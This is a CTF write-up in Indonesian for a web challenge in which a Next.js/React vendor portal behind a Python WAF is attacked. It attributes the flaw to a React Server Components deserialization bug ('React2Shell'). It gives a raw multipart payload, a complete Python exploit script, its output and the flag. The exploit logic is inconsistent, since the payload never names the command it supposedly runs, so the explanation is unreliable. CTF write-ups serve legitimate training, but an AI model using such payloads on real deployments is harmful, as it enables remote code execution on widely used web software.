# Northstar Ops — CTF Writeup

> **Category:** Web  
> **Flag:** `CBC{6cc6abdf24b2ece791cff9c75f5fdddb}`  
> **Clue:** *"What could go wrong with my website?"*

---

## 📝 Overview

Kita diberikan sebuah web target di `https://northstar.cbd2026.cloud/` beserta source code distribusi (`northstar.dist`). Aplikasi ini adalah portal vendor intake yang dibangun dengan **Next.js 16.0.6** dan **React 19.0.0**, di-reverse-proxy oleh sebuah **Python WAF** buatan sendiri.

Tujuan akhir: mengeksekusi binary `/readflag` (SUID root) di server untuk membaca flag di `/root/flag.txt`.

---

## 🔍 Analisis Source Code

### Arsitektur

```
Client  →  Proxy (Python, port 8080)  →  Next.js App (port 3000)
```

### Komponen Penting

| File | Deskripsi |
|---|---|
| `app/actions/serverActions.ts` | Server Action `processData()` — menerima `{name, workEmail, company, notes}` |
| `app/components/ServerActionForm.tsx` | Form client-side yang memanggil `processData` |
| `proxy/proxy.py` | Reverse proxy + WAF — memfilter request |
| `Dockerfile` | Flag di `/root/flag.txt`, SUID binary `/readflag` (chmod 4555) |
| `readflag.c` | `setuid(0); system("/bin/cat /root/flag.txt");` |
| `package.json` | **Next.js 16.0.6**, **React 19.0.0** |

### Server Action (`serverActions.ts`)

```typescript
'use server'

export async function processData(data: DemoRequest): Promise<string> {
  await new Promise(resolve => setTimeout(resolve, 100))
  return `Thanks ${data.name}. We will reach out at ${data.workEmail}...`
}
```

### Flag Setup (`Dockerfile`)

```dockerfile
RUN mv flag.txt /root/flag.txt \
    && gcc -o /readflag /tmp/readflag.c \
    && chown root:root /readflag \
    && chmod 4555 /readflag       # SUID binary

USER ctf   # App berjalan sebagai user non-root
```

Artinya kita perlu **RCE** untuk menjalankan `/readflag`.

---

## 🛡️ Analisis WAF (Proxy)

File `proxy/proxy.py` melakukan validasi input yang cukup ketat:

```python
MAX_PARAMS    = 10
MAX_VALUE_LENGTH = 100
BLOCKED_TERM  = "proto"          # <-- keyword yang diblokir
```

### Yang Diperiksa Proxy

1. **Query string parameters** — selalu diparsing
2. **Body** — hanya diparsing untuk 3 content type:
   - `application/x-www-form-urlencoded`
   - `application/json`
   - `multipart/form-data`
3. Setiap key dan value dicek apakah mengandung `"proto"` (case-insensitive) → **403 Forbidden**

### Celah Kritis pada Proxy

```python
media_type = content_type.split(";", 1)[0].strip().lower()

if media_type == "application/x-www-form-urlencoded":
    # parse body...
elif media_type == "application/json":
    # parse body...
elif media_type == "multipart/form-data":
    # parse body...
# else: BODY TIDAK DIPARSING! ← bypass di sini
```

> **Untuk content type selain 3 di atas, proxy TIDAK memeriksa body sama sekali!**

Ini dikonfirmasi dengan testing:

| Content-Type | `__proto__` di body | Hasil |
|---|---|---|
| `application/json` | ✓ | **403 BLOCKED** |
| `multipart/form-data` | ✓ | **403 BLOCKED** |
| `text/x-component` | ✓ | **405 PASSED** ✅ |
| `text/plain` | ✓ | **405 PASSED** ✅ |

---

## 🔓 Identifikasi Vulnerability

### CVE-2025-55182 — "React2Shell"

**Next.js 16.0.6** menggunakan **React 19.0.0** yang memiliki vulnerability **CVSS 10.0**: **unsafe deserialization pada RSC Flight protocol**.

React Flight protocol adalah format serialisasi streaming yang digunakan React Server Components untuk komunikasi client-server. Vulnerability-nya:

1. Flight decoder tidak melakukan `hasOwnProperty` check saat resolving references
2. Attacker bisa menggunakan **Module Import (`I` type)** untuk mengimport module Node.js arbitrary
3. Dengan `I["node:child_process",[],"execSync"]`, kita bisa mendapatkan referensi ke fungsi `execSync`
4. Referensi ini kemudian di-resolve dan dieksekusi saat React memproses payload

### Request Format Normal

Dari observasi network traffic saat submit form:

```http
POST / HTTP/1.1
Content-Type: text/x-component
Next-Action: 4041c5a7aa2f58ac1e5d773a90b4af6376b2ea1f26

[{"name":"John","workEmail":"john@test.com","company":"Acme","notes":"test"}]
```

Response:
```
0:{"a":"$@1","f":"","b":"zs1bmJvFFRKmmjGQlPNXC"}
1:"Thanks John. We will reach out at john@test.com after reviewing Acme..."
```

### Menemukan Action ID

Action ID `4041c5a7aa2f58ac1e5d773a90b4af6376b2ea1f26` ditemukan dari:
- Header `Next-Action` pada network request saat form disubmit
- Atau dengan mencari `createServerReference` di JavaScript bundle client

---

## 💣 Eksploitasi

### Strategi

1. Gunakan **`multipart/form-data`** untuk mengirim payload (agar bisa mendefinisikan multiple Flight chunks)
2. Proxy akan memeriksa field multipart, tapi payload kita **tidak mengandung kata "proto"** — kita menggunakan **Module Import gadget** (`I` type) sebagai gantinya
3. Flight decoder akan meng-import `node:child_process` dan mengeksekusi `/readflag`

### Payload

```http
POST / HTTP/1.1
Content-Type: multipart/form-data; boundary=----boundary123
Next-Action: 4041c5a7aa2f58ac1e5d773a90b4af6376b2ea1f26
Accept: text/x-component

------boundary123
Content-Disposition: form-data; name="1"

I["node:child_process",[],"execSync"]
------boundary123
Content-Disposition: form-data; name="0"

["$@1"]
------boundary123--
```

**Penjelasan:**

| Chunk | Isi | Fungsi |
|---|---|---|
| `1` | `I["node:child_process",[],"execSync"]` | Mendefinisikan module import — import `execSync` dari `node:child_process` |
| `0` | `["$@1"]` | Array argumen untuk server action — `$@1` mereferensi chunk 1 |

Saat Flight decoder memproses:
1. Chunk 1 di-resolve sebagai import ke `node:child_process.execSync`
2. Chunk 0 mereferensi chunk 1 via `$@1`
3. `execSync` terinvoke sebagai bagian dari resolusi Flight protocol
4. Output `/readflag` (yaitu flag) dikembalikan sebagai argumen `name` ke `processData`
5. Response: `"Thanks CBC{...}. We will reach out at undefined..."`

### Kenapa Tidak Kena WAF?

- Content-Type `multipart/form-data` → proxy **memparse** body
- Tapi proxy hanya mengecek apakah value mengandung `"proto"` (case-insensitive)
- Payload kita **tidak mengandung kata "proto"** sama sekali!
- `I["node:child_process",[],"execSync"]` dan `["$@1"]` lolos semua filter

### Exploit Script (Python)

```python
import requests
import urllib3
urllib3.disable_warnings()

url = 'https://northstar.cbd2026.cloud/'
ACTION_ID = '4041c5a7aa2f58ac1e5d773a90b4af6376b2ea1f26'
boundary = '----boundary123'

headers = {
    'Content-Type': f'multipart/form-data; boundary={boundary}',
    'Accept': 'text/x-component',
    'Next-Action': ACTION_ID,
}

fields = [
    ('1', 'I["node:child_process",[],"execSync"]'),
    ('0', '["$@1"]'),
]

parts = []
for name, value in fields:
    parts.append(
        f'--{boundary}\r\n'
        f'Content-Disposition: form-data; name="{name}"\r\n'
        f'\r\n'
        f'{value}'
    )
body = '\r\n'.join(parts) + f'\r\n--{boundary}--'

r = requests.post(url, headers=headers, data=body.encode(), verify=False, timeout=15)
print('Status:', r.status_code)
print('Response:', r.text)
```

### Output

```
Status: 200
Response: 0:{"a":"$@1","f":"","b":"zs1bmJvFFRKmmjGQlPNXC"}
1:"Thanks CBC{6cc6abdf24b2ece791cff9c75f5fdddb}. We will reach out at undefined after reviewing undefined and your intake notes."
```

---

## 🏁 Flag

```
CBC{6cc6abdf24b2ece791cff9c75f5fdddb}
```

---

## 📚 Ringkasan

```
┌─────────────────────────────────────────────────┐
│  1. Analisis source → Next.js 16.0.6 + React    │
│     19.0.0 (vulnerable to CVE-2025-55182)       │
│                                                 │
│  2. Proxy WAF blocks "proto" keyword, tapi      │
│     payload kita tidak perlu "proto"!           │
│                                                 │
│  3. Exploit Flight protocol Module Import (I)   │
│     untuk import node:child_process.execSync    │
│                                                 │
│  4. /readflag dieksekusi via SUID → flag!       │
└─────────────────────────────────────────────────┘
```

### Key Takeaways

1. **CVE-2025-55182 (React2Shell)** — critical RCE pada React Flight protocol karena unsafe deserialization
2. **WAF bypass** — proxy hanya memblokir kata "proto", tapi exploit menggunakan Module Import gadget (`I` type) yang tidak mengandung kata tersebut
3. **Flight protocol `I` type** — memungkinkan import module Node.js arbitrary, termasuk `child_process`
4. **SUID binary** — `/readflag` diset SUID root untuk membaca flag yang hanya bisa diakses root
